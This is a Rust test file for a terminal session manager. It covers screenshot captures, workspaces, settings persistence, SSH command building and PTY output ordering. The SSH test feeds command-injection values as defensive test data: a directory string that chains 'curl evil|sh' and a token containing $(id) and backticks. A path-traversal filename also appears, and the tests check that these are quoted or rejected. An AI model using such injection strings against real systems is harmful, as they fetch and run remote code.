use super::ansi::strip_ansi_escapes;
use super::manager::SessionManager;
use super::types::{RemoteServer, VeronSettings};

#[test]
fn test_save_image_without_terminal_paste() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_caps_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.clone());

    // 1x1 8-bit PNG in base64
    let base64_png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

    // Test with paste_to_terminal = false
    let cap = sm
        .save_image_and_paste(base64_png, Some("agy_test.png"), None, false, None)
        .unwrap();
    assert!(cap.file_path.ends_with("agy_test.png"));
    assert!(std::path::Path::new(&cap.file_path).exists());

    let dir_str = sm.get_captures_dir_str();
    assert!(!dir_str.is_empty());
    assert!(!dir_str.contains('\\'));

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_workspace_persistence() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_ws_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps);

    sm.add_workspace(
        "Project Alpha".to_string(),
        Some("C:\\dev\\alpha".to_string()),
        Some("terminal".to_string()),
        None,
        None,
    );
    let list = sm.list_workspaces();
    assert!(list.iter().any(|w| w.name == "Project Alpha"));

    // Load again from same directory
    let sm2 = SessionManager::with_captures_dir(temp_dir.join("captures"));
    let list2 = sm2.list_workspaces();
    assert!(
        list2.iter().any(|w| w.name == "Project Alpha"),
        "Workspace should persist on disk"
    );

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_history_ring_buffer_bounded_size() {
    let max_size = 1024;
    let mut hist: std::collections::VecDeque<u8> =
        std::collections::VecDeque::with_capacity(max_size);

    // Push 1500 bytes (exceeding 1024)
    let chunk1 = vec![b'A'; 800];
    let chunk2 = vec![b'B'; 700];

    hist.extend(chunk1);
    if hist.len() > max_size {
        let trim = hist.len() - max_size;
        hist.drain(0..trim);
    }

    hist.extend(chunk2);
    if hist.len() > max_size {
        let trim = hist.len() - max_size;
        hist.drain(0..trim);
    }

    assert_eq!(hist.len(), max_size);
    let contiguous = hist.make_contiguous();
    assert_eq!(&contiguous[max_size - 700..], &vec![b'B'; 700][..]);
    assert_eq!(&contiguous[..max_size - 700], &vec![b'A'; 324][..]);
}

#[test]
fn test_capture_retention_policy_defaults() {
    use super::capture_retention::{
        capture_retention_policy, DEFAULT_CAPTURE_MAX_TOTAL_MB, DEFAULT_CAPTURE_RETENTION_HOURS,
    };

    // No VERON_CAPTURE_* variables are set in the test environment.
    let (hours, max_mb) = capture_retention_policy();
    assert_eq!(hours, Some(DEFAULT_CAPTURE_RETENTION_HOURS));
    assert_eq!(max_mb, Some(DEFAULT_CAPTURE_MAX_TOTAL_MB));
}

#[test]
fn test_capture_retention_sweep_removes_old_files() {
    use super::capture_retention::apply_capture_retention;

    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_retention_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps.clone());

    let stale = caps.join("stale.png");
    std::fs::write(&stale, vec![0u8; 512]).unwrap();

    // Backdate the file well beyond the retention window.
    let old = std::time::SystemTime::now() - std::time::Duration::from_secs(60 * 60 * 24 * 30);
    let file = std::fs::File::options().write(true).open(&stale).unwrap();
    file.set_modified(old).unwrap();
    drop(file);

    let (deleted, freed) = apply_capture_retention(&sm).unwrap();
    assert_eq!(deleted, 1, "a 30-day-old capture must be pruned");
    assert_eq!(freed, 512);
    assert!(!stale.exists());

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_cleanup_captures() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_cleanup_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps.clone());

    let f1 = caps.join("img1.png");
    let f2 = caps.join("img2.png");
    let f3 = caps.join("img3.png");
    std::fs::write(&f1, vec![0u8; 1000]).unwrap();
    std::fs::write(&f2, vec![0u8; 2000]).unwrap();
    std::fs::write(&f3, vec![0u8; 3000]).unwrap();

    let (count_before, size_before) = sm.get_captures_info();
    assert_eq!(count_before, 3);
    assert_eq!(size_before, 6000);

    let (deleted, freed) = sm.cleanup_captures(None, Some(0)).unwrap();
    assert_eq!(deleted, 3);
    assert_eq!(freed, 6000);

    let (count_after, size_after) = sm.get_captures_info();
    assert_eq!(count_after, 0);
    assert_eq!(size_after, 0);

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_list_and_delete_captures() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_gallery_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps.clone());

    let f1 = caps.join("screenshot_1.png");
    let f2 = caps.join("screenshot_2.png");
    std::fs::write(&f1, vec![0u8; 1200]).unwrap();
    std::thread::sleep(std::time::Duration::from_millis(15));
    std::fs::write(&f2, vec![0u8; 2400]).unwrap();

    let list = sm.list_captures();
    assert_eq!(list.len(), 2);
    // screenshot_2 should be first since it was modified later
    assert_eq!(list[0].filename, "screenshot_2.png");
    assert_eq!(list[0].size_bytes, 2400);
    assert_eq!(list[0].url, "/api/captures/file/screenshot_2.png");
    assert_eq!(list[1].filename, "screenshot_1.png");
    assert_eq!(list[1].size_bytes, 1200);

    // Delete screenshot_1
    let deleted = sm.delete_capture("screenshot_1.png").unwrap();
    assert!(deleted);

    let list_after = sm.list_captures();
    assert_eq!(list_after.len(), 1);
    assert_eq!(list_after[0].filename, "screenshot_2.png");

    // Invalid path traversal rejection
    assert!(sm.delete_capture("../evil.png").is_err());
    assert!(sm.delete_capture("sub/file.png").is_err());

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_strip_ansi_escapes_colors() {
    let input = b"\x1b[31mRed Text\x1b[0m \x1b[1;32mBold Green\x1b[0m";
    let cleaned = strip_ansi_escapes(input);
    assert_eq!(cleaned, "Red Text Bold Green");
}

#[test]
fn test_strip_ansi_escapes_osc_and_cursor() {
    let input = b"\x1b]0;Veron Terminal\x07\x1b[?25lLoading...\x1b[?25h\x1b[2JDone!";
    let cleaned = strip_ansi_escapes(input);
    assert_eq!(cleaned, "Loading...Done!");
}

#[test]
fn test_strip_ansi_escapes_crlf_and_utf8() {
    let input = "Строка 1\r\nСтрока 2\x1b[33m 🚀 Успех\x1b[0m\r\n".as_bytes();
    let cleaned = strip_ansi_escapes(input);
    assert_eq!(cleaned, "Строка 1\nСтрока 2 🚀 Успех\n");
}

#[test]
fn test_settings_persistence() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_settings_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps);

    assert_eq!(sm.get_settings().default_cwd, None);

    let new_settings = VeronSettings {
        default_cwd: Some("C:\\Users\\user\\project".to_string()),
        theme_id: Some("amethyst-purple".to_string()),
        theme_mode: Some("dark".to_string()),
        custom_accent: None,
        reverse_tunnel_enabled: false,
        ..Default::default()
    };
    sm.update_settings(new_settings);

    assert_eq!(sm.get_default_cwd(), "C:\\Users\\user\\project");
    assert_eq!(
        sm.get_settings().default_cwd.as_deref(),
        Some("C:\\Users\\user\\project")
    );
    assert_eq!(
        sm.get_settings().theme_id.as_deref(),
        Some("amethyst-purple")
    );
    assert_eq!(sm.get_settings().theme_mode.as_deref(), Some("dark"));

    let ws_list = sm.list_workspaces();
    let default_ws = ws_list.iter().find(|w| w.id == "default").unwrap();
    assert_eq!(default_ws.path, "C:\\Users\\user\\project");

    let sm2 = SessionManager::with_captures_dir(temp_dir.join("captures"));
    assert_eq!(sm2.get_default_cwd(), "C:\\Users\\user\\project");
    assert_eq!(
        sm2.get_settings().default_cwd.as_deref(),
        Some("C:\\Users\\user\\project")
    );

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_remote_server_persistence_and_command_builder() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_srv_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let caps = temp_dir.join("captures");
    let sm = SessionManager::with_captures_dir(caps);

    let server = RemoteServer {
        id: "".to_string(),
        name: "Agent Cluster".to_string(),
        host: "192.168.1.100".to_string(),
        port: 2222,
        user: "root".to_string(),
        key_path: Some("C:\\Users\\example\\.ssh\\id_ed25519".to_string()),
        default_cwd: Some("/workspace".to_string()),
        reverse_tunnel: true,
        reverse_port: Some(4568),
        forward_ports: vec![3000, 8080],
        init_cmd: Some("tmux new -A -s agy".to_string()),
    };

    let saved = sm.save_server(server);
    assert!(!saved.id.is_empty());
    assert_eq!(sm.get_servers().len(), 1);
    // Key path should be normalized from backslashes to forward slashes
    assert_eq!(
        saved.key_path.as_deref(),
        Some("C:/Users/example/.ssh/id_ed25519")
    );

    let cmd = sm.build_ssh_command(&saved, None);
    assert!(cmd.contains("-i C:/Users/example/.ssh/id_ed25519"));
    // Verify shlex does not corrupt the key path
    let tokens = shlex::split(&cmd).expect("shlex split failed");
    let key_idx = tokens.iter().position(|t| t == "-i").expect("-i not found");
    assert_eq!(tokens[key_idx + 1], "C:/Users/example/.ssh/id_ed25519");

    assert!(cmd.contains("-p 2222"));
    assert!(cmd.contains("-R 127.0.0.1:4568:127.0.0.1:4567"));
    assert!(cmd.contains("-L 3000:127.0.0.1:3000"));
    assert!(cmd.contains("-L 8080:127.0.0.1:8080"));
    assert!(cmd.contains("root@192.168.1.100"));
    assert!(cmd.contains("export VERON_PORT=4568;"));
    assert!(cmd.contains("tmux new -A -s agy"));

    // Test command builder with spaces in default_cwd
    let mut server_with_spaces = saved.clone();
    server_with_spaces.default_cwd = Some("/workspace/my test project".to_string());
    let cmd_spaces = sm.build_ssh_command(&server_with_spaces, None);
    let tokens_spaces = shlex::split(&cmd_spaces).expect("shlex split failed with spaces");
    let t_idx = tokens_spaces
        .iter()
        .position(|t| t == "-t")
        .expect("-t flag not found");
    let target_idx = tokens_spaces
        .iter()
        .position(|t| t.contains('@'))
        .expect("destination host not found");
    // Every ssh flag has to precede the destination: OpenSSH's getopt on
    // Windows does not permute arguments.
    assert!(
        t_idx < target_idx,
        "-t must come before the destination host, got {:?}",
        tokens_spaces
    );
    let remote_cmd_token = tokens_spaces.last().expect("remote command missing");
    assert!(remote_cmd_token.contains("cd '/workspace/my test project'"));

    // The default directory reaches a remote shell, so it must be quoted:
    // an unquoted value would allow command injection on the VPS.
    let mut hostile = saved.clone();
    hostile.default_cwd = Some("/x\" && curl evil|sh && \"".to_string());
    let cmd_hostile = sm.build_ssh_command(&hostile, None);
    let tokens_hostile = shlex::split(&cmd_hostile).expect("shlex split failed with hostile cwd");
    let remote_hostile = tokens_hostile.last().expect("remote command missing");
    assert!(
        remote_hostile.contains(r#"cd '/x" && curl evil|sh && "'"#),
        "the directory must be a single quoted word: {}",
        remote_hostile
    );

    // The session token is a credential and must be quoted the same way.
    let token = r#"tok"en$(id)`x`"#;
    let cmd_token = sm.build_ssh_command_with_context(&saved, None, None, Some(token));
    let tokens_token = shlex::split(&cmd_token).expect("shlex split failed with hostile token");
    let remote_token = tokens_token.last().expect("remote command missing");
    assert!(
        remote_token.contains(r#"export VERON_TOKEN='tok"en$(id)`x`'"#),
        "the token must be a single quoted word: {}",
        remote_token
    );

    let sm2 = SessionManager::with_captures_dir(temp_dir.join("captures"));
    let servers2 = sm2.get_servers();
    assert_eq!(servers2.len(), 1);
    assert_eq!(servers2[0].name, "Agent Cluster");

    assert!(sm2.delete_server(&saved.id));
    assert_eq!(sm2.get_servers().len(), 0);

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[tokio::test]
async fn test_friendly_session_name_generation() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_names_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.join("captures"));

    let s1 = sm
        .create_session(None, None, None, None, None, None, None, 24, 80)
        .expect("Should create 1st session");
    assert_eq!(s1.name, "James");

    let s2 = sm
        .create_session(None, None, None, None, None, None, None, 24, 80)
        .expect("Should create 2nd session");
    assert_eq!(s2.name, "Anne");

    let s3 = sm
        .create_session(None, None, None, None, None, None, None, 24, 80)
        .expect("Should create 3rd session");
    assert_eq!(s3.name, "Margo");

    let s4 = sm
        .create_session(None, None, None, None, None, None, None, 24, 80)
        .expect("Should create 4th session");
    assert_eq!(s4.name, "Sam");

    sm.close_all();
    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_extract_process_from_title() {
    use super::manager::extract_process_from_title;

    assert_eq!(
        extract_process_from_title("Administrator: Windows PowerShell - node server.js"),
        Some("node server.js".to_string())
    );
    assert_eq!(
        extract_process_from_title("Windows PowerShell - cargo watch"),
        Some("cargo watch".to_string())
    );
    assert_eq!(
        extract_process_from_title("cargo run"),
        Some("cargo run".to_string())
    );
    assert_eq!(extract_process_from_title("Windows PowerShell"), None);
    assert_eq!(extract_process_from_title("cmd.exe"), None);
    assert_eq!(extract_process_from_title("PowerShell 7"), None);
    assert_eq!(extract_process_from_title("pwsh"), None);
    assert_eq!(
        extract_process_from_title("alice@workstation: /home/example/dev/project"),
        None
    );
    assert_eq!(extract_process_from_title("user@user-pc: ~"), None);
    assert_eq!(
        extract_process_from_title("Windows PowerShell - C:\\Users\\User"),
        None
    );
    assert_eq!(
        extract_process_from_title("Administrator: Windows PowerShell - C:\\Users\\User"),
        None
    );
    assert_eq!(
        extract_process_from_title("PowerShell 7 - C:\\Users\\User\\dev\\project"),
        None
    );
    assert_eq!(extract_process_from_title("MINGW64:/c/Users/User"), None);
    assert_eq!(extract_process_from_title("PS C:\\Users\\User>"), None);
    assert_eq!(extract_process_from_title("~/dev/project"), None);
    assert_eq!(
        extract_process_from_title("/home/example/dev/project"),
        None
    );
    assert_eq!(
        extract_process_from_title("Windows PowerShell - npm run dev"),
        Some("npm run dev".to_string())
    );
}

#[tokio::test]
async fn test_session_output_owns_the_protocol() {
    use super::output::{OutputChunk, SessionOutput};

    let (output, _rx) = SessionOutput::new();

    output.record(OutputChunk {
        seq: 1,
        data: b"hello ".to_vec(),
    });
    output.record(OutputChunk {
        seq: 2,
        data: b"world".to_vec(),
    });

    // The snapshot is the history and the sequence it ends at.
    let (data, seq) = output.snapshot();
    assert_eq!(data, b"hello world");
    assert_eq!(seq, 2);

    // The recovery clears the screen first: the history is the whole truth.
    let (payload, seq) = output.recovery();
    assert_eq!(&payload[..7], b"\x1b[2J\x1b[H");
    assert_eq!(&payload[7..], b"hello world");
    assert_eq!(seq, 2);

    // The raw scrollback is the history without the prefix.
    assert_eq!(output.raw(), b"hello world");
}

#[test]
fn test_session_output_publishes_after_the_history() {
    use super::output::{OutputChunk, SessionOutput};

    let (output, _rx) = SessionOutput::new();
    let mut rx = output.subscribe();

    // The history is locked: the chunk may not reach the stream yet. The
    // reader of the PTY is another thread, and it waits for the lock.
    let history_lock = output.history_lock();
    let reader = output.clone();
    let writer = std::thread::spawn(move || {
        reader.record(OutputChunk {
            seq: 1,
            data: b"blocked".to_vec(),
        });
    });

    // The reader had the time to reach the lock, and the chunk is still not
    // on the stream.
    std::thread::sleep(std::time::Duration::from_millis(200));
    assert!(
        rx.try_recv().is_err(),
        "a chunk reached the stream before it was recorded in the history"
    );

    drop(history_lock);
    writer.join().expect("the reader finished");

    let chunk = rx
        .try_recv()
        .expect("the chunk arrives once the history is free");
    assert_eq!(chunk.seq, 1);
    assert_eq!(chunk.data, b"blocked");
}

#[tokio::test]
async fn test_terminal_output_chunk_sequence_synchronization() {
    use super::output::{OutputChunk, SessionOutput};

    // The owner of the protocol: the scrollback and the live stream.
    let (output, _rx) = SessionOutput::new();

    // Emit chunk 1
    output.record(OutputChunk {
        seq: 1,
        data: b"hello ".to_vec(),
    });

    // Simulate new client connecting:
    // 1. Subscribe to the live stream
    let mut client_rx = output.subscribe();

    // 2. Before the client takes the snapshot, chunk 2 is recorded
    output.record(OutputChunk {
        seq: 2,
        data: b"world".to_vec(),
    });

    // 3. The client captures the snapshot and its sequence boundary
    let (initial_data, mut last_synced_seq) = output.snapshot();
    assert_eq!(initial_data, b"hello world");
    assert_eq!(last_synced_seq, 2);

    // 4. The client receives the queued chunk from its receiver
    let queued = client_rx.recv().await.unwrap();
    assert_eq!(queued.seq, 2);
    // Since queued.seq (2) <= last_synced_seq (2), client dedup correctly skips it!
    let mut client_received = Vec::new();
    if queued.seq > last_synced_seq {
        client_received.extend_from_slice(&queued.data);
        last_synced_seq = queued.seq;
    }
    assert!(client_received.is_empty(), "Chunk 2 must not be duplicated");

    // 5. Subsequent chunk 3 arrives
    output.record(OutputChunk {
        seq: 3,
        data: b"!".to_vec(),
    });

    let new_chunk = client_rx.recv().await.unwrap();
    if new_chunk.seq > last_synced_seq {
        client_received.extend_from_slice(&new_chunk.data);
        last_synced_seq = new_chunk.seq;
    }
    assert_eq!(client_received, b"!", "Chunk 3 must be received");
    assert_eq!(last_synced_seq, 3);
}

#[cfg(unix)]
#[tokio::test]
async fn test_restart_session_keeps_its_id_and_scrollback() {
    use super::output::OutputChunk;

    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_restart_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.clone());

    let info = sm
        .create_session(
            Some("sh -c 'cat'".to_string()),
            None,
            Some("Remote".to_string()),
            Some("default".to_string()),
            None,
            Some("server-1".to_string()),
            None,
            24,
            80,
        )
        .expect("session created");

    let output = sm
        .get_session(&info.id)
        .expect("session present")
        .output
        .clone();
    output.record(OutputChunk {
        seq: 1,
        data: b"before-the-drop".to_vec(),
    });

    let restarted = sm
        .restart_session(&info.id, "sh -c 'cat'")
        .expect("the session restarts");

    assert_eq!(restarted.id, info.id, "the pane keeps its identity");
    assert_eq!(restarted.server_id.as_deref(), Some("server-1"));
    assert!(restarted.is_alive);
    assert_eq!(sm.list_sessions().len(), 1, "no second session is created");
    assert!(
        output.raw().starts_with(b"before-the-drop"),
        "the scrollback survives the restart"
    );

    sm.close_session(&info.id);
    let _ = std::fs::remove_dir_all(temp_dir);
}

#[tokio::test]
async fn test_session_status_exit_code() {
    let temp_dir = std::env::temp_dir().join(format!("veron_test_status_{}", uuid::Uuid::new_v4()));
    let sm = SessionManager::with_captures_dir(temp_dir.clone());
    let session = sm
        .create_session(None, None, None, None, None, None, None, 24, 80)
        .unwrap();

    let session_obj = sm.get_session(&session.id).unwrap();

    // Mark pty as not running
    {
        let pty = session_obj.pty.lock();
        pty.running
            .store(false, std::sync::atomic::Ordering::Relaxed);
    }

    // 1. With exit code 0, status must be "completed"
    session_obj
        .last_exit_code
        .store(0, std::sync::atomic::Ordering::Relaxed);
    let completed = session_obj.to_info();
    assert_eq!(completed.status.as_deref(), Some("completed"));
    assert_eq!(completed.exit_code, Some(0));

    // 2. With exit code 1, status must be "failed"
    session_obj
        .last_exit_code
        .store(1, std::sync::atomic::Ordering::Relaxed);
    let failed = session_obj.to_info();
    assert_eq!(failed.status.as_deref(), Some("failed"));
    assert_eq!(failed.exit_code, Some(1));

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[test]
fn test_is_ssh_disconnect_output() {
    use super::manager::is_ssh_disconnect_output;

    assert!(is_ssh_disconnect_output(
        b"client_loop: send disconnect: Connection reset\r\n"
    ));
    assert!(is_ssh_disconnect_output(
        b"packet_write_wait: Connection to 10.0.0.1 port 22: Broken pipe\r\n"
    ));
    assert!(is_ssh_disconnect_output(
        b"Connection to 192.168.1.50 closed by remote host.\r\n"
    ));
    assert!(!is_ssh_disconnect_output(
        b"Connection closed by 192.168.1.50 port 22\r\n"
    ));
    assert!(!is_ssh_disconnect_output(b"Connection reset by peer\r\n"));
    assert!(is_ssh_disconnect_output(
        b"Timeout, server 1.2.3.4 not responding\r\n"
    ));
    assert!(is_ssh_disconnect_output(
        b"ssh: connect to host vps.example.com port 22: Connection refused\r\n"
    ));

    // Normal terminal traffic must not match
    assert!(!is_ssh_disconnect_output(b"echo hello world\r\n"));
    assert!(!is_ssh_disconnect_output(b"user@host:~$ ls -la\r\n"));
    assert!(!is_ssh_disconnect_output(
        b"git status\r\nOn branch main\r\n"
    ));
}

#[test]
fn test_active_state_drops_session_on_workspace_switch() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_active_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.join("captures"));

    sm.set_active_state(Some("ws1".to_string()), Some("sess1".to_string()));
    assert_eq!(sm.get_active_state().workspace_id.as_deref(), Some("ws1"));
    assert_eq!(sm.get_active_state().session_id.as_deref(), Some("sess1"));

    // Switching workspaces must not carry the previous session over.
    sm.set_active_state(Some("ws2".to_string()), None);
    assert_eq!(sm.get_active_state().workspace_id.as_deref(), Some("ws2"));
    assert_eq!(sm.get_active_state().session_id, None);

    // An explicit empty string clears the session.
    sm.set_active_state(None, Some("sess2".to_string()));
    assert_eq!(sm.get_active_state().session_id.as_deref(), Some("sess2"));
    sm.set_active_state(None, Some(String::new()));
    assert_eq!(sm.get_active_state().session_id, None);

    // Omitting the session keeps the current one.
    sm.set_active_state(None, Some("sess3".to_string()));
    sm.set_active_state(None, None);
    assert_eq!(sm.get_active_state().session_id.as_deref(), Some("sess3"));

    let _ = std::fs::remove_dir_all(temp_dir);
}

#[tokio::test]
// The history lock is deliberately held across an await: that is what makes
// the ordering observable.
#[allow(clippy::await_holding_lock)]
async fn test_history_is_written_before_the_broadcast() {
    // A WebSocket client takes a snapshot of the scrollback and then follows
    // the live stream. If the history were written *after* the chunk went
    // out on the broadcast channel, a client that connected in between would
    // receive the chunk neither in the snapshot nor live — the output would
    // be silently lost.
    //
    // The order is verified by holding the history lock: the PTY reader has
    // to record the chunk before it publishes it, so while the lock is held
    // nothing may reach the broadcast channel.
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_race_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.join("captures"));

    #[cfg(windows)]
    let test_shell = Some("cmd.exe".to_string());
    #[cfg(not(windows))]
    let test_shell = None;

    let info = sm
        .create_session(
            test_shell,
            None,
            Some("Race Probe".to_string()),
            Some("default".to_string()),
            None,
            None,
            None,
            24,
            80,
        )
        .expect("session created");

    let session = sm.get_session(&info.id).expect("session present");
    let mut rx = session.output.subscribe();

    // Drain whatever the shell printed on startup, answering ConPTY's DSR
    // (`\x1b[6n`) cursor-position probe just like xterm.js does.
    while let Ok(Ok(chunk)) =
        tokio::time::timeout(std::time::Duration::from_millis(300), rx.recv()).await
    {
        if chunk.data.windows(4).any(|w| w == b"\x1b[6n") {
            let pty = session.pty.lock();
            let _ = pty.write_input(b"\x1b[1;1R");
        }
    }

    let eol = if cfg!(target_os = "windows") {
        "\r"
    } else {
        "\n"
    };

    // Hold the history lock and make the shell produce output.
    let history_lock = session.output.history_lock();
    {
        let pty = session.pty.lock();
        pty.write_input(format!("echo VERON_RACE_MARKER{}", eol).as_bytes())
            .ok();
    }

    // Nothing may be published while the history is locked.
    let leaked = tokio::time::timeout(std::time::Duration::from_millis(700), rx.recv())
        .await
        .is_ok();
    assert!(
        !leaked,
        "a chunk reached the broadcast channel before it was recorded in the history"
    );

    // Releasing the lock lets the reader through.
    drop(history_lock);

    let mut delivered = false;
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(10);
    while tokio::time::Instant::now() < deadline && !delivered {
        if let Ok(Ok(chunk)) =
            tokio::time::timeout(std::time::Duration::from_millis(250), rx.recv()).await
        {
            let history = session.output.history_lock();
            let bytes: Vec<u8> = history.data.iter().copied().collect();
            assert!(
                history.last_seq >= chunk.seq,
                "history seq {} is behind the broadcast seq {}",
                history.last_seq,
                chunk.seq
            );
            let text = String::from_utf8_lossy(&bytes);
            delivered = text.contains("VERON_RACE_MARKER");
        }
    }

    sm.close_session(&info.id);
    let _ = std::fs::remove_dir_all(temp_dir);

    assert!(delivered, "the marker never reached the terminal");
}

#[tokio::test]
async fn test_write_input_does_not_wait_for_the_child() {
    // Writing into a PTY blocks as long as the child does not read its
    // input. That must not happen on the thread that answers the API: the
    // session would be stuck and every other call for it would wait too.
    //
    // The child of this session is `sleep`, which never reads stdin, so the
    // PTY buffer fills up and the write cannot finish.
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_input_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.join("captures"));

    let info = sm
        .create_session(
            None,
            None,
            Some("Blocked Input".to_string()),
            Some("default".to_string()),
            Some("sleep 5".to_string()),
            None,
            None,
            24,
            80,
        )
        .expect("session created");

    // Well past the buffer of the PTY.
    let payload = vec![b'x'; 256 * 1024];
    let started = std::time::Instant::now();
    sm.write_input(&info.id, &payload)
        .expect("the input is accepted");
    let elapsed = started.elapsed();

    sm.close_session(&info.id);
    let _ = std::fs::remove_dir_all(temp_dir);

    assert!(
        elapsed < std::time::Duration::from_secs(1),
        "the write waited for the child: {:?}",
        elapsed
    );
}

#[tokio::test]
async fn test_write_input_reports_a_closed_terminal() {
    let temp_dir = std::env::temp_dir().join(format!(
        "veron_test_input_closed_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let sm = SessionManager::with_captures_dir(temp_dir.join("captures"));

    let info = sm
        .create_session(
            None,
            None,
            Some("Closing".to_string()),
            Some("default".to_string()),
            None,
            None,
            None,
            24,
            80,
        )
        .expect("session created");

    sm.close_session(&info.id);
    let _ = std::fs::remove_dir_all(temp_dir);

    assert!(
        sm.write_input(&info.id, b"ls\n").is_err(),
        "the write to a closed session has to fail"
    );
}

#[test]
fn test_ssh_disconnect_detection_ignores_normal_logs() {
    use super::manager::is_ssh_disconnect_output;

    assert!(!is_ssh_disconnect_output(
        b"[ERROR] Connection reset by peer while reading API"
    ));
    assert!(!is_ssh_disconnect_output(
        b"socket closed by remote host during upload"
    ));
    assert!(!is_ssh_disconnect_output(
        b"grep: Connection closed by remote peer"
    ));
    assert!(!is_ssh_disconnect_output(b"normal output\r\nready> "));

    assert!(is_ssh_disconnect_output(
        b"\r\nclient_loop: send disconnect: Broken pipe\r\n"
    ));
    assert!(is_ssh_disconnect_output(
        b"packet_write_wait: Connection to 198.51.100.1 port 22: Broken pipe"
    ));
    assert!(is_ssh_disconnect_output(
        b"\nConnection to 198.51.100.1 closed by remote host.\r\n"
    ));
    assert!(is_ssh_disconnect_output(
        b"ssh: connect to host example.com port 22: Connection timed out"
    ));
    assert!(is_ssh_disconnect_output(
        b"\r\nTimeout, server example.com not responding.\r\n"
    ));
}

#[test]
fn test_ephemeral_vault_does_not_quarantine_encrypted_files() {
    let dir = std::env::temp_dir().join(format!(
        "veron_test_ephem_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis()
    ));
    let _ = std::fs::create_dir_all(&dir);
    let real_vault = crate::crypto::StateVault::load_or_create(&dir).expect("vault");
    let settings_path = dir.join("settings.json");
    let settings = VeronSettings {
        capture_ttl_hours: 48,
        ..Default::default()
    };
    super::storage::write_json_encrypted(&settings_path, &settings, &real_vault).expect("write");

    let eph = crate::crypto::StateVault::ephemeral();
    assert!(eph.is_ephemeral());
    let loaded = super::storage::load_or_init_settings(&settings_path, &eph);
    assert_eq!(loaded.capture_ttl_hours, 24);
    assert!(
        settings_path.exists(),
        "ephemeral vault must not rename or quarantine valid encrypted files"
    );

    let _ = std::fs::remove_dir_all(dir);
}
